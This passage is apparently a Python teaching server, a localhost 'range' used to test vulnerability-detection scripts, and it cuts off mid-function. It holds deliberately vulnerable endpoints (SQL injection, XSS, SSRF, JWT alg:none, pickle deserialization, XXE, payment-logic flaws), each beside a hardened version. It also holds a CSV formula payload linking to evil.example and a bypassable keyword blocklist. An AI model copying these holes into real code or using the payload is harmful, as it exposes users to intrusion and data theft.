#!/usr/bin/env python3
"""
range.py [--port 18087] [--updir up]

ARTEX 攻击技能族自证靶场 —— 故意含漏洞的教学用目标，stdlib only。
仅供测试本仓库 skills/ 下攻击技能的检测脚本；绑定 127.0.0.1，不要暴露到网络。

覆盖的缺陷（真实语义，非模拟回显）：
  /api/user?id=      SQL 注入（sqlite 字符串拼接：报错/布尔真实可判）
  /greet?name=       反射 XSS（text/html 不转义）
  /ping?url=         SSRF（服务端真实发起 HTTP 请求）
  /api/order/<id>    IDOR（不校验对象归属，双账号 alice/bob）
  /api/whoami        JWT alg:none 接受（不验签即信 claims）
  /redeem            竞态（check 与 set 之间 sleep 0.05 的 TOCTOU 窗口）
  /upload + /up/<n>  上传：保存后按"迷你解析器"执行 php 回显探针
  /search?q=         命令注入语义模拟（echo 回显 / sleep 时间差，受白名单约束）
  /render?tpl=       SSTI 语义模拟（{{N*M}} 算术求值）
  /hidden-admin-portal   目录爆破目标
  /oauth/*           OAuth 流程缺陷（redirect_uri 前缀绕过、code 复用）
  /profile + /admin/view  二阶注入（存储值进另一 SQL 上下文）
  /merge + /config   原型污染（__proto__ 无守卫合并）
  /nosql/login       NoSQL 操作符注入（$ne/$regex 原样解释）
  /reset + /inbox/<u> 密码重置投毒（链接 host 取自 X-Forwarded-Host）
  /avatar/<u>.js     缓存欺骗（私有数据 + 可缓存后缀）
  /version /api /api/v1/*  容器/编排面（k8s 匿名可读；/api/v1/secrets 403 RBAC 基线）
  /containers/json /v2/keys/ /pods  Docker API / etcd v2 / kubelet 未授权只读 mock
  /cloud-cred/*      云凭据 mock（whoami/list-buckets/list-instances，Bearer token 校验）
  POST /api/profile  CSRF（Cookie 会话写端点：无 token、不校验 Origin、Cookie 无 SameSite）
  POST /api/profile/secure  CSRF 加固版（要求 X-CSRF-Token 且校验 Origin）→ 探针必须判安全
  /shop/*            支付流程（结算页 / 下单漏洞版与加固版 / 支付状态 / 回调 / 成功页 / 模拟支付平台）
                     结算页隐藏价格字段；/shop/order 信任客户端 price 与负数 qty；回调接口无签名校验、
                     不核对金额；成功页不复查支付状态；已支付订单重复回调再次发货
  /auth/logout /auth/password  会话生命周期（漏洞版：登出/改密后旧 token 仍有效；/secure 加固版吊销）
  POST /login-secure 下发 HttpOnly + SameSite=Lax + Secure 的会话 Cookie（对照 /login 的无保护 Cookie）
  /captcha/*         验证码（/new 签发；/verify 漏洞版可重用且不绑定会话；/secure 一次性；
                     /leaky 响应里直接返回答案；/client-only 只做前端校验）
  /api/me            敏感信息泄露（响应多返回 password_hash 与内部 note；/clean 加固版只返回必要字段）
  /debug/error       报错页泄露堆栈与路径；/backup.zip.bak 备份文件；/api/users 管理接口（普通 token 可调 = 垂直越权）
  /api/cors          CORS 配置错误（反射 Origin + Allow-Credentials；/secure 固定白名单）
  /reviews + /product/reviews  存储型 XSS（评价内容原样进商品页；/secure 转义输出）
  /download?file=    路径穿越（漏洞版直接拼接路径可读到存储目录之外的诱饵文件；/secure 限制在目录内）
  /api/login-limit   接口限流（漏洞版无限速；/secure 按账号 + IP 滑动窗口限速，超限返回 429）
  /dom/search        DOM 型 XSS（页面脚本把地址栏参数直接写进 innerHTML；/secure 用 textContent 安全写入）
  /account/settings  点击劫持（漏洞版无防嵌入响应头，页面含可被诱骗点击的按钮；/secure 下发 X-Frame-Options: DENY
                     与 CSP frame-ancestors 'none'）
  /graphql           GraphQL（漏洞版：introspection 开启、字段建议、别名批量、无凭据可查他人订单；
                     /graphql/secure：introspection 关闭、鉴权生效）
  /deserialize       Python pickle 反序列化（漏洞版：真的反序列化并执行无.Sleep 的无害 gadget；
                     /deserialize/secure：拒绝非白名单格式）
  /cache/page        缓存投毒（漏洞版：缓存键只看路径、忽略 X-Forwarded-Host，非键输入回显进被缓存的响应；
                     /cache/page/secure：响应不可缓存）
  /actuator/env     组件管理端未授权（漏洞版：读到含密钥的环境变量；/secure：403）
  POST /api/import   XXE（漏洞版展开 DTD 外部实体并读到诱饵配置文件；/api/import/secure 拒绝 DTD/ENTITY）
  /go?next=          CRLF 注入（漏洞版把 next 原样写进 Location 响应头，可注入额外响应头；
                     /go/secure 拒绝含 CR/LF 或非相对路径）
  GET /export/reviews.csv   CSV 公式注入（漏洞版把以 = + - @ 开头的单元格原样导出；
                     /export/reviews/secure.csv 加单引号前缀使其失效）
  /api/products?q=   盲注深度（漏洞版：布尔逐位读 secret、UNION 读 orders 表、堆叠写标记；
                     /api/products/secure 参数化查询，校验加固
                     /api/products/noerr 关闭报错回显——证明无报错时仍能靠布尔/时间判别）
  /api/orders?sort=  ORDER BY 注入（漏洞版把 sort 拼进查询，case when 布尔翻转顺序；
                     /api/orders/secure 白名单校验列名）
  POST /api/coupon   JSON 内嵌 SQL 注入（漏洞版：body 里的值拼进 SQL，验证两层解析语义；
                     /api/coupon/secure 参数化）
  /api/lookup?ip=    带外时间差注入（漏洞版：payload 触发真实 sleep，判定不依赖响应内容；
                     /api/lookup/secure 参数化）
  /api/filter?tag=   WAF 风格过滤后的注入（漏洞版：关键字黑名单过滤但可被等价变形绕过；
                     /api/filter/secure 参数化，绕过不成立）
"""
import argparse, csv, hashlib, hmac, html, io, json, base64, os, pickle, re, shutil, sqlite3, tempfile, threading, time, urllib.parse, urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

JWT_SECRET = b"range-secret"
USERS = {"alice": "password123", "bob": "password123"}
ORDERS = {1001: {"owner": "alice", "item": "flag-artifact", "secret": "A1-8899"},
          1002: {"owner": "alice", "item": "alpha", "secret": "A2-7711"},
          2001: {"owner": "bob",   "item": "beta",  "secret": "B1-6633"}}
CODES = {"RANGE-CODE": {"used": False}}
REDEEM_LOCK = threading.Lock()

# ---- 授权门后新增技能族的靶场数据 ----
OAUTH_CLIENT = "demo-app"
OAUTH_SECRET = "demo-secret"
OAUTH_CODES = {}                       # code -> {"user":..., "used": False}
RESET_TOKENS = {}                      # user -> {"token":..., "link":...}（模拟邮件投递）
POLLUTE_PROTO = {"site": "demo", "greeting": "hello"}   # 模拟 JS 的"原型对象"
POLLUTED = {}                          # __proto__ 合并落点（无守卫）
NOSQL_USERS = {"admin": {"pw": "s3cr3t!", "role": "admin"},
               "alice": {"pw": "password123", "role": "user"}}
STORED_PROFILES = {}                   # user -> nick（二阶注入的存储位）
EMAILS = {"alice": "alice@corp.test", "admin": "root@corp.test"}  # 缓存欺骗的"私有数据"
MOCK_CRED = "mock-cred-token-12345678"  # 云凭据 mock 的有效 token（经 Bearer 头校验）

# ---- CSRF / 支付流程靶场数据 ----
CSRF_SECRET = "range-csrf-secret"            # 加固版端点的 token 种子（按会话派生）
CSRF_TOKENS = {}                             # user -> token
SHOP_ORDERS = {}                             # order_id -> dict（金额/状态/卡密）
SHOP_SEQ = [3000]
SHOP_LOCK = threading.Lock()
PAY_GATEWAY_KEY = "range-gateway-key"        # 支付平台回调签名密钥（漏洞版接口不校验）
CARD_KEYS = {"card-demo-1": "CARD-AAAA-1111", "card-demo-2": "CARD-BBBB-2222"}

# ---- 会话生命周期 / 验证码 / 信息泄露 / 垂直越权 / CORS 靶场数据 ----
# 会话版本号：签发 token 时写入 claims["v"]。加固版接口比对版本，登出/改密时递增 → 旧 token 失效。
SESSION_VERSION = {u: 1 for u in USERS}
REVOKED_SECURE = set()                # 加固版登出后进入黑名单的 token
USER_PASSWORDS = dict(USERS)          # 可被 /auth/password 修改的密码表
CAPTCHAS = {}                         # captcha_id -> answer
CAPTCHA_USED = set()                  # 加固版：已用过的 captcha_id
ROLES = {"alice": "admin", "bob": "user"}   # 垂直越权：bob 是普通用户，但 /api/users 不校验角色

# ---- 存储型 XSS / 路径穿越 / 限流 靶场数据 ----
REVIEWS = []                            # 存储型 XSS 的存储位：商品评价原样保存、原样输出
FILES_ROOT = os.path.join(tempfile.gettempdir(), "range-files-" + str(os.getpid()))   # /download 的根目录
FILES_BAIT_DIR = os.path.join(FILES_ROOT, "..", "range-secret-" + str(os.getpid()))    # 穿越目标：根目录之外的同级诱饵目录
RATE_LIMIT = {}                         # 限流：键 -> [时间戳...]（/api/login-limit/secure 使用）
RATE_LIMIT_MAX = 5                      # 加固版：每账号 60 秒内最多 5 次失败
RATE_LIMIT_WINDOW = 60.0
RATE_LOCK = threading.Lock()

# ---- GraphQL / 反序列化 / 缓存投毒 / 组件管理端 靶场数据 ----
GQL_SCHEMA = {
    "types": [
        {"name": "User", "fields": ["id", "username", "email", "role", "passwordHash"]},
        {"name": "Order", "fields": ["id", "item", "secret", "owner"]},
        {"name": "Query", "fields": ["user", "order", "orders"]},
    ]
}
GQL_FIELDS = {"user": ["id", "username", "email", "role", "passwordHash"],
              "order": ["id", "item", "secret", "owner"]}
GQL_SUGGEST = {"nott": "nickname", "emial": "email", "oder": "order"}   # 拼错时的字段建议
CACHE_STORE = {}          # 假缓存：path -> body（漏洞版忽略请求头，缓存键只有路径）
CACHE_MARK = "cbpoison42"

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def b64u_dec(s): return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))

def issue_jwt(user, versioned=False):
    header = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    claims = {"user": user, "role": "user", "exp": int(time.time()) + 3600}
    if versioned:
        claims["v"] = SESSION_VERSION.get(user, 1)   # 加固版：绑定会话版本，改密/登出后可吊销
    payload = b64u(json.dumps(claims).encode())
    sig = b64u(hmac.new(JWT_SECRET, (header + "." + payload).encode(), hashlib.sha256).digest())
    return header + "." + payload + "." + sig

def claims_user(token):
    # 不验签地取出 token 里的用户名（仅用于吊销时定位会话版本）
    try:
        return json.loads(b64u_dec(token.split(".")[1])).get("user", "")
    except Exception:
        return ""

def check_jwt_secure(token):
    # 加固版验签：签名必须有效；token 带版本号（/login-secure 签发）时再比对会话版本与黑名单。
    # 旧式 token（/login 签发，无 v）只验签——这样角色校验、字段裁剪等加固点能被独立验证，
    # 不会因为 token 形态不同而全部退化成 401。
    claims, err = check_jwt(token)
    if err or not claims:
        return None, err or "bad token"
    if "v" in claims:
        if token in REVOKED_SECURE:
            return None, "token revoked"
        if claims["v"] != SESSION_VERSION.get(claims["user"]):
            return None, "stale session"
    return claims, None

def csrf_token_for(user):
    # 加固版端点：token 按用户派生，一次签发可复用（模拟会话级 token）
    tok = CSRF_TOKENS.get(user)
    if not tok:
        tok = hmac.new(CSRF_SECRET.encode(), user.encode(), hashlib.sha256).hexdigest()[:16]
        CSRF_TOKENS[user] = tok
    return tok

def pay_sign(order_id, amount, status):
    # 支付平台的回调签名（HMAC）；只有持有 PAY_GATEWAY_KEY 的一方能生成
    return hmac.new(PAY_GATEWAY_KEY.encode(), ("%s|%s|%s" % (order_id, amount, status)).encode(),
                    hashlib.sha256).hexdigest()[:32]

def check_jwt(token):
    # 返回 (claims, err)；漏洞点：alg=none 时不验签直接信任 payload
    try:
        h, p, s = token.split(".")
        alg = json.loads(b64u_dec(h)).get("alg")
        if alg == "none":
            return json.loads(b64u_dec(p)), None  # 漏洞：不验签
        expect = b64u(hmac.new(JWT_SECRET, (h + "." + p).encode(), hashlib.sha256).digest())
        if not hmac.compare_digest(expect, s):
            return None, "bad signature"
        return json.loads(b64u_dec(p)), None
    except Exception as e:
        return None, str(e)

def db_query(user_input):
    # 漏洞点：id 直接拼接进 SQL
    con = sqlite3.connect(":memory:")
    try:
        con.execute("CREATE TABLE users (id INT, username TEXT, role TEXT)")
        con.executemany("INSERT INTO users VALUES (?,?,?)", [(1, "alice", "admin"), (2, "bob", "user"), (3, "carol", "user")])
        cur = con.execute("SELECT id, username, role FROM users WHERE id = " + user_input)
        rows = cur.fetchall()
        return {"rows": rows}, None
    except Exception as e:
        return None, str(e)
    finally:
        con.close()

# ---- XXE / CRLF / CSV 公式注入 辅助 ----
XXE_ENTITY_RE = re.compile(r'<!ENTITY\s+(\w+)\s+SYSTEM\s+["\']([^"\']+)["\']\s*>', re.I | re.S)
FORMULA_PREFIXES = ("=", "+", "-", "@", "\t", "\r")
CSV_FORMULA_CELL = "=HYPERLINK(\"http://evil.example/\"&A1,\"click\")"

def sandbox_file_read(uri):
    """XXE 靶场的沙箱读取：只允许读本进程自建的根目录与同级诱饵目录；
    其他真实文件一律返回 None（避免漏洞版被拿来读系统文件）。"""
    if not uri.lower().startswith("file://"):
        return None
    p = urllib.parse.unquote(uri[7:])
    if re.match(r"^/[A-Za-z]:", p):   # file:///C:/... -> C:/...
        p = p[1:]
    real = os.path.realpath(p)
    allowed = (os.path.realpath(FILES_ROOT) + os.sep, os.path.realpath(FILES_BAIT_DIR) + os.sep)
    if not any(real.startswith(a) for a in allowed):
        return None
    try:
        with open(real, encoding="utf-8", errors="ignore") as f:
            return f.read(2000)
    except Exception:
        return None

def xxe_expand(body):
    """极简 DTD 实体展开（漏洞版脆弱解析器语义）：识别 <!ENTITY name SYSTEM "file://...">，
    把 &name; 替换为文件内容。加固版 /api/import/secure 直接拒绝 DTD，不走到这里。"""
    ents = {}
    for name, uri in XXE_ENTITY_RE.findall(body):
        content = sandbox_file_read(uri)
        if content is not None:
            ents[name] = content
    out = body
    for name, content in ents.items():
        out = out.replace("&%s;" % name, content)
    return out, ents

def csv_export_reviews(secure=False):
    buf = io.StringIO()
    w = csv.writer(buf, lineterminator="\r\n")
    w.writerow(["author", "text"])
    for r in REVIEWS:
        row = [r.get("author", ""), r.get("text", "")]
        if secure:
            # 加固：公式字符开头的单元格前置单引号，电子表格会按文本处理
            row = [("'" + c if c[:1] in FORMULA_PREFIXES else c) for c in row]
        w.writerow(row)
    return buf.getvalue()

EVAL_RE = re.compile(r"\{\{\s*(\d+)\s*([+*])\s*(\d+)\s*\}\}")
ECHO_RE = re.compile(r"echo\s+([A-Za-z0-9_\- ]{1,40})")
SLEEP_RE = re.compile(r"sleep\s+(\d)")
PHP_RE = re.compile(r"<\?php\s+echo\s+md5\(['\"]([A-Za-z0-9_\-]{1,64})['\"]\);\s*\?>")

# ---- 注入深度扩展：盲注逐位读 / UNION / 堆叠 / ORDER BY / JSON 内嵌 / 带外时间差 / WAF 过滤 ----
# 靶场用一个共享的 sqlite 文件库承载这些端点，使 UNION 读表、堆叠写标记都能真实发生。
DEEP_DB = os.path.join(tempfile.gettempdir(), "range-deep-%d.db" % os.getpid())
DEEP_SECRET = "RANGE-DEEP-SECRET-7421"     # 盲注要逐位读出的目标
DEEP_STACK_MARK = "RANGE-STACKED-MARK"      # 堆叠注入写入的标记
DEEP_COUPONS = {}                           # JSON 内嵌注入端点的数据
WAF_KEYWORDS = ["select", "union", " or ", " and "]   # 只拦关键字，不拦引号与注释符——典型可绕过黑名单

def deep_db():
    con = sqlite3.connect(DEEP_DB, timeout=5)
    con.execute("PRAGMA journal_mode=WAL")
    return con

def deep_db_init():
    con = deep_db()
    try:
        con.execute("DROP TABLE IF EXISTS products")
        con.execute("DROP TABLE IF EXISTS orders")
        con.execute("DROP TABLE IF EXISTS audit")
        con.execute("DROP TABLE IF EXISTS heavy")
        con.execute("CREATE TABLE products (id INT, name TEXT, price INT)")
        con.execute("CREATE TABLE orders (id INT, owner TEXT, secret TEXT)")
        con.execute("CREATE TABLE audit (note TEXT)")
        # heavy 表只用于「时间差注入」的靶场：注入的笛卡尔积子查询对它做自连接，
        # 3000 行实测约 0.24s（基线 0.00s），延迟来自 SQL 真正执行。
        con.execute("CREATE TABLE heavy (x INT)")
        con.executemany("INSERT INTO products VALUES (?,?,?)",
                        [(1, "widget", 10), (2, "gadget", 20), (3, "doohickey", 30)])
        con.executemany("INSERT INTO orders VALUES (?,?,?)",
                        [(1001, "alice", DEEP_SECRET), (2001, "bob", "B-DEEP-0000")])
        con.execute("WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x < 3000) "
                    "INSERT INTO heavy SELECT x FROM c")
        con.commit()
    finally:
        con.close()

def waf_filter(s):
    """模拟「关键字黑名单」WAF：命中的关键字被删掉（不是报错）。
    这正是可被等价变形绕过的典型写法——只删词、不做参数化。
    关键语义是**单趟扫描**（一次 re.sub，不回扫删除后的结果）：真实黑名单就是这样工作的，
    所以 `UNUNIONION` 删掉中间的 `UNION` 后会拼回 `UNION` 而通过——
    如果回扫（递归删到没有匹配为止），双写绕过就不成立，那是不真实的靶场。"""
    pat = re.compile("|".join(re.escape(k) for k in sorted(WAF_KEYWORDS, key=len, reverse=True)), re.I)
    return pat.sub("", s)

UPDIR = "up"

class Handler(BaseHTTPRequestHandler):
    server_version = "RangeApp/1.0"

    # ---------- helpers ----------
    def reply(self, code, body, ctype="application/json; charset=utf-8", extra=None):
        b = body.encode() if isinstance(body, str) else body
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(b)))
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(b)

    def json(self, code, obj):
        self.reply(code, json.dumps(obj, ensure_ascii=False))

    def json_setcookie(self, code, obj, cookie):
        # 下发会话 Cookie（刻意不带 SameSite，供 CSRF 探针判定跨站可达性）
        self.reply(code, json.dumps(obj, ensure_ascii=False), extra={"Set-Cookie": cookie})

    def body_str(self):
        n = int(self.headers.get("Content-Length", 0) or 0)
        return self.rfile.read(n).decode("utf-8", "ignore") if n else ""

    def cookie_token(self):
        c = self.headers.get("Cookie", "")
        for part in c.split(";"):
            k, _, v = part.strip().partition("=")
            if k == "token":
                return v
        return None

    def log_message(self, fmt, *args):
        return

    # ---------- routes ----------
    def do_GET(self):
        pr = urllib.parse.urlparse(self.path)
        q = urllib.parse.parse_qs(pr.query, keep_blank_values=True)
        path = pr.path
        if path == "/api/user":
            ident = (q.get("id") or ["1"])[0]
            res, err = db_query(ident)  # 漏洞：拼接
            if err:
                self.reply(500, "query failed: " + err, "text/plain; charset=utf-8")
            else:
                self.json(200, res)
        elif path == "/greet":
            name = (q.get("name") or ["guest"])[0]
            self.reply(200, "<h1>hello " + name + "</h1>", "text/html; charset=utf-8")  # 漏洞：不转义
        elif path == "/ping":
            url = (q.get("url") or [""])[0]
            if not url:
                self.json(400, {"error": "url required"})
                return
            try:  # 漏洞：服务端按用户给的 URL 发请求
                with urllib.request.urlopen(url, timeout=5) as r:
                    data = r.read(200)
                    self.json(200, {"fetched_status": r.status, "len": len(data), "snippet": data.decode("utf-8", "ignore")[:120]})
            except Exception as e:
                self.json(200, {"fetched_status": 0, "err": str(e)})
        elif path.startswith("/api/order/"):
            oid = path.rsplit("/", 1)[-1]
            token = self.cookie_token() or ""
            claims, err = check_jwt(token)
            if err or not claims:
                self.json(401, {"error": "auth required"})
                return
            order = ORDERS.get(int(oid)) if oid.isdigit() else None
            if not order:
                self.json(404, {"error": "not found"})
                return
            # 漏洞：不校验 order["owner"] == claims["user"]
            self.json(200, {"id": int(oid), "owner": order["owner"], "item": order["item"], "secret": order["secret"]})
        elif path == "/api/whoami":
            token = self.headers.get("Authorization", "").replace("Bearer ", "") or self.cookie_token() or ""
            claims, err = check_jwt(token)
            if err or not claims:
                self.json(401, {"error": err or "no token"})
            else:
                self.json(200, {"claims": claims, "note": "alg=none accepted" if json.loads(base64.urlsafe_b64decode(token.split(".")[0] + "==" * 2)).get("alg") == "none" else "verified"})
        elif path == "/render":
            tpl = (q.get("tpl") or [""])[0]
            out = EVAL_RE.sub(lambda m: str(int(m.group(1)) + int(m.group(3)) if m.group(2) == "+" else int(m.group(1)) * int(m.group(3))), tpl)
            self.reply(200, out, "text/plain; charset=utf-8")
        elif path == "/search":
            qv = (q.get("q") or [""])[0]
            if SLEEP_RE.search(qv):  # 命令注入语义模拟：受控白名单
                time.sleep(min(int(SLEEP_RE.search(qv).group(1)), 3))
            m = ECHO_RE.search(qv)
            out = m.group(1).strip() if m else "no output"
            self.reply(200, "cmd output: " + out, "text/plain; charset=utf-8")
        elif path == "/hidden-admin-portal":
            self.reply(200, "admin portal: secret ops area", "text/plain; charset=utf-8")
        elif path == "/oauth/authorize":
            # 缺陷 1：redirect_uri 只做【前缀】匹配 → https://app.demo.evil.io 绕过
            rid = (q.get("redirect_uri") or [""])[0]
            user = (q.get("user") or ["alice"])[0]
            state = (q.get("state") or [""])[0]
            if not rid.startswith("https://app.demo"):
                self.json(400, {"error": "redirect_uri not allowed"})
                return
            code = "OC" + hashlib.md5((rid + user + str(time.time())).encode()).hexdigest()[:12]
            OAUTH_CODES[code] = {"user": user, "used": False}
            sep = "&" if "?" in rid else "?"
            loc = rid + sep + "code=" + code + ("&state=" + state if state else "")
            self.reply(302, "redirect", "text/plain; charset=utf-8", {"Location": loc})
        elif path == "/admin/view":
            # 二阶注入 sink：STORED_PROFILES 里存的 nick 被【另一处】拼进 SQL
            user = (q.get("user") or ["alice"])[0]
            nick = STORED_PROFILES.get(user, "")
            con = sqlite3.connect(":memory:")
            try:
                con.execute("CREATE TABLE t (username TEXT, nick TEXT)")
                con.execute("INSERT INTO t VALUES ('alice','alice-nick')")
                cur = con.execute("SELECT username, nick FROM t WHERE username='" + user + "' AND nick='" + nick + "'")  # 漏洞：二阶拼接
                self.json(200, {"rows": cur.fetchall()})
            except Exception as e:
                self.reply(500, "second-order query failed: " + str(e), "text/plain; charset=utf-8")
            finally:
                con.close()
        elif path == "/config":
            # 原型污染的可见面："新对象"继承被污染的原型键
            merged = dict(POLLUTE_PROTO); merged.update(POLLUTED)
            self.json(200, {"config": merged, "polluted_keys": sorted(POLLUTED.keys())})
        elif path.startswith("/avatar/"):
            # 缓存欺骗：私有数据被当静态资源返回，且响应可缓存
            name = path[len("/avatar/"):]
            user = name.rsplit(".", 1)[0] if "." in name else name
            self.reply(200, json.dumps({"user": user, "email": EMAILS.get(user, "unknown@corp.test")}, ensure_ascii=False),
                       "application/javascript; charset=utf-8",
                       {"Cache-Control": "public, max-age=300"})
        elif path.startswith("/inbox/"):
            # 模拟邮件收件箱：能看到投毒后的重置链接长什么样
            user = path[len("/inbox/"):]
            info = RESET_TOKENS.get(user)
            self.json(200, {"user": user, "reset_link": (info or {}).get("link", "")})
        elif path == "/version":
            # 容器面 mock：k8s gitVersion 与 Docker ApiVersion 共用一个版本端点
            self.json(200, {"gitVersion": "v1.29.4", "major": "1", "minor": "29", "gitCommit": "mock-commit",
                            "ApiVersion": "1.47.2", "Os": "linux", "Arch": "amd64"})
        elif path == "/api":
            self.json(200, {"kind": "APIVersions", "versions": ["v1"], "serverAddressByClientCIDRs": []})
        elif path == "/api/v1/namespaces":
            self.json(200, {"kind": "NamespaceList", "apiVersion": "v1",
                            "items": [{"metadata": {"name": "default"}}]})
        elif path == "/api/v1/pods":
            self.json(200, {"kind": "PodList", "apiVersion": "v1", "items": []})
        elif path == "/api/v1/secrets":
            # 基线：secrets 读取被 RBAC 拒绝 → 探针必须判 AUTH 而不是 HIT
            self.json(403, {"kind": "Status", "apiVersion": "v1", "status": "Failure",
                            "message": "secrets is forbidden: User cannot list resource", "reason": "Forbidden", "code": 403})
        elif path == "/containers/json":
            # Docker API 未授权（2375 暴露语义）：只读容器清单
            self.reply(200, json.dumps([{"Id": "a1b2c3d4e5f60011", "Image": "nginx:latest",
                                         "Names": ["/range-web"], "State": "running"}]), "application/json")
        elif path == "/v2/keys/":
            # etcd v2 未授权读：只列目录前缀，不放真实 secret 值
            self.json(200, {"action": "get", "node": {"key": "/", "dir": True,
                                                      "nodes": [{"key": "/registry", "dir": True}]}})
        elif path == "/pods":
            # kubelet 10250 匿名只读
            self.json(200, {"kind": "PodList", "apiVersion": "v1", "items": []})
        elif path.startswith("/cloud-cred/"):
            # 云凭据 mock：Bearer 校验失败 → 403（探针必须判 AUTH）；只读枚举端点
            tok = self.headers.get("Authorization", "").replace("Bearer ", "")
            if tok != MOCK_CRED:
                self.json(403, {"error": "SignatureDoesNotMatch: invalid credential"})
                return
            sub = path[len("/cloud-cred/"):]
            if sub == "whoami":
                self.json(200, {"account": "acs:mock::1024330011:root", "cloud": "mock-cloud",
                                "arn_prefix": "acs:ram::1024330011:role/prod"})
            elif sub == "list-buckets":
                self.json(200, {"buckets": ["corp-prod-assets", "corp-backup-logs"]})
            elif sub == "list-instances":
                self.json(200, {"instances": ["i-bp1mock123abc"]})
            else:
                self.json(404, {"error": "no such endpoint"})
        elif path == "/api/csrf-token":
            # 加固版端点的 token 签发：需登录
            claims, err = check_jwt(self.cookie_token() or "")
            if err or not claims:
                self.json(401, {"error": "auth required"}); return
            self.json(200, {"csrf_token": csrf_token_for(claims["user"])})
        elif (path.startswith("/captcha/") or path.startswith("/auth/") or path.startswith("/api/cors")
              or path.startswith("/product/reviews") or path.startswith("/download")
              or path in ("/api/me", "/api/me/clean", "/api/users", "/api/users/secure",
                          "/debug/error", "/backup.zip.bak")):
            self.misc_get(path, q)
        elif path.startswith("/dom/") or path.startswith("/account/"):
            self.client_side_get(path)
        elif path in ("/graphql", "/graphql/secure"):
            self.graphql_get(path, q)
        elif path.startswith("/cache/page"):
            self.cache_get(path)
        elif path.startswith("/actuator/env"):
            self.actuator_get(path)
        elif path in ("/go", "/go/secure"):
            self.go_get(path, q)
        elif path in ("/export/reviews.csv", "/export/reviews/secure.csv"):
            self.export_get(path)
        elif path.startswith("/api/products") or path.startswith("/api/orders") \
                or path.startswith("/api/lookup") or path.startswith("/api/filter"):
            self.deep_get(path, q)
        elif path.startswith("/shop/"):
            self.shop_get(path, q)
        elif path.startswith("/up/"):
            name = os.path.basename(urllib.parse.unquote(path[len("/up/"):]))
            fp = os.path.join(UPDIR, name)
            if not os.path.isfile(fp):
                self.json(404, {"error": "not found"})
                return
            with open(fp, "rb") as f: content = f.read().decode("utf-8", "ignore")
            if name.endswith(".php"):  # 迷你"解析器"：只执行 echo md5('...') 探针形态
                m = PHP_RE.search(content)
                if m:
                    self.reply(200, hashlib.md5(m.group(1).encode()).hexdigest(), "text/plain")
                    return
            self.reply(200, content, "text/plain; charset=utf-8")
        else:
            self.reply(404, "the page you requested does not exist here" * 3, "text/plain; charset=utf-8")

    # ---------- shop（支付流程）GET ----------
    def shop_get(self, path, q):
        sub = path[len("/shop/"):]
        if sub == "status":
            # 漏洞①（前端信任）：支付状态由前端轮询这个接口决定是否展示结果，
            # 本身返回真实状态；但 /shop/success 不复查它（见下）
            oid = (q.get("order_id") or [""])[0]
            o = SHOP_ORDERS.get(oid)
            if not o:
                self.json(404, {"error": "no such order"}); return
            self.json(200, {"order_id": oid, "paid": o["status"] == "paid", "status": o["status"]})
        elif sub == "success":
            # 漏洞②（步骤跳过）：成功页只按 order_id 取内容，不复查支付状态
            oid = (q.get("order_id") or [""])[0]
            o = SHOP_ORDERS.get(oid)
            if not o:
                self.json(404, {"error": "no such order"}); return
            self.json(200, {"order_id": oid, "status": o["status"], "card_key": o["card_key"],
                            "note": "rendered without re-checking payment"})
        elif sub == "status/secure":
            # 加固版支付状态：未支付订单不返回任何履约内容，且响应带 no-store（不被本地覆盖以外的方式缓存）
            oid = (q.get("order_id") or [""])[0]
            o = SHOP_ORDERS.get(oid)
            if not o:
                self.json(404, {"error": "no such order"}); return
            paid = o["status"] == "paid"
            self.json(200, {"order_id": oid, "paid": paid, "status": o["status"],
                            "card_key": o["card_key"] if paid else None})
        elif sub == "checkout":
            # 结算页：价格和数量放在隐藏字段里，前端把它们原样提交给 /shop/order
            # （练习「Elements 面板改隐藏字段 → 结算金额是否变化」）
            sku = (q.get("sku") or ["card-year"])[0]
            price = {"card-week": 10, "card-year": 500}.get(sku, 500)
            page = ("<!doctype html><meta charset=utf-8><title>结算</title>"
                    "<h1>结算页</h1><p>商品：%s　单价：%s 元</p>"
                    "<form method=POST action=/shop/order>"
                    "<input type=hidden name=sku value='%s'>"
                    "<input type=hidden name=price value='%s'>"
                    "<label>数量 <input name=qty value=1></label>"
                    "<button>去结算</button></form>" % (html.escape(sku), price, html.escape(sku), price))
            self.reply(200, page, "text/html; charset=utf-8")
        else:
            self.json(404, {"error": "no such shop endpoint"})

    # ---------- GraphQL（迷你实现：introspection / 字段建议 / 别名批量 / 鉴权） ----------
    def graphql_exec(self, query, variables, secure):
        """执行一条 GraphQL 查询。漏洞版与加固版的差别只有两处：
        漏洞版：introspection 开着、Order 类查询不校验身份与归属；
        加固版：introspection 关闭、Order 类查询必须带有效 token 且只能读自己的订单。"""
        q = query or ""
        errs = []
        # __typename：最小可用性探针
        if re.search(r"__typename", q):
            return {"data": {"__typename": "Query"}}, errs
        # introspection
        if re.search(r"__schema", q):
            if secure:
                errs.append({"message": "introspection is disabled"})
                return {"errors": errs}, errs
            return {"data": {"__schema": GQL_SCHEMA}}, errs
        # 字段建议：请求不存在的字段时给 Did you mean
        for wrong, right in GQL_SUGGEST.items():
            if re.search(r"\b%s\b" % wrong, q):
                errs.append({"message": "Cannot query field \"%s\" on type \"Query\". Did you mean \"%s\"?" % (wrong, right)})
                return {"errors": errs}, errs
        # 别名批量：a: user(id:1) b: user(id:2)
        data = {}
        for alias, typ, ident in re.findall(r"(\w+)\s*:\s*(user|order)\s*\(\s*id\s*:\s*(\d+)\s*\)", q):
            if typ == "user":
                data[alias] = {"__typename": "User", "id": int(ident),
                               "username": "user%s" % ident, "email": "user%s@corp.test" % ident,
                               "role": "user", "passwordHash": "md5-%s" % ident}
            else:
                if secure:
                    claims, err = check_jwt(self.cookie_token() or "")
                    if err or not claims:
                        errs.append({"message": "unauthorized"})
                        return {"errors": errs}, errs
                    o = ORDERS.get(int(ident))
                    if not o or o["owner"] != claims["user"]:
                        errs.append({"message": "forbidden"})
                        return {"errors": errs}, errs
                    data[alias] = {"__typename": "Order", "id": int(ident), "item": o["item"],
                                   "secret": o["secret"], "owner": o["owner"]}
                else:
                    # 漏洞：无凭据即可读任意订单（水平越权）
                    o = ORDERS.get(int(ident))
                    if o:
